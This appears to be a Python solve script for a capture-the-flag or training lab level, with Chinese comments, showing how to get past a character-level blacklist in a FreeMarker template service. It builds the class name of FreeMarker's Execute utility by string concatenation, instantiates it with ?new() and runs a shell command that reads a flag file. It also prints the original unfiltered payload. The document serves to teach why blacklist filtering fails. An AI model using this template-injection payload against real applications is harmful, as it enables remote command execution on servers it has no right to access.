"""L3 · 绕过天真黑名单（19181）

filtered 模式在模板渲染前删掉这些连续字样：
    Execute / Runtime / ProcessBuilder / freemarker.template.utility
    java.lang / cat / /flag

但 FTL 是真正的模板语言，字符串能用 + 拼接。把类名和命令拆成
不含完整敏感词的片段，渲染时拼回来，黑名单就挡不住：
    "freemarker" + ".template." + "utility." + "Exe" + "cute"

注意黑名单故意没删 ?new——它是 FTL 语法，删了会让 payload 从语法层失效，
那样练不到「字符串拼接绕过」这个点。这里练的是：过滤在字符层，
拼接在语义层，两者不在同一抽象层，绕过是必然的。

跑法：python3 03_bypass.py
"""

import sys

from _util import FILTERED, find_flag, render


def main():
    print("L3 · 黑名单绕过\n")

    # 每个字符串片段都不含黑名单里的完整连续字样
    tpl = ('<#assign cn="freemarker" + ".template." + "utility." + "Exe" + "cute">'
           '<#assign ex=cn?new()>'
           '${ex("ca" + "t /fl" + "ag_l3")}')

    print("  原始 payload（会被删空）:")
    print('    <#assign ex="freemarker.template.utility.Execute"?new()>'
          '${ex("cat /flag_l3")}')
    print("\n  拼接后的 payload（不含完整敏感词）:")
    print("    %s\n" % tpl)

    r = render(FILTERED, tpl)
    print("  服务端收到的 template: %s" % r.get("template", ""))
    print("  rendered: %s" % r["rendered"].strip())

    flag = find_flag(r["rendered"])
    if not flag:
        print("[-] 没拿到 flag。", file=sys.stderr)
        return 1

    print("\n[+] L3 flag: %s" % flag)
    print("    要点：黑名单删字符，FTL 拼接用语义。不同层，绕过必然。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
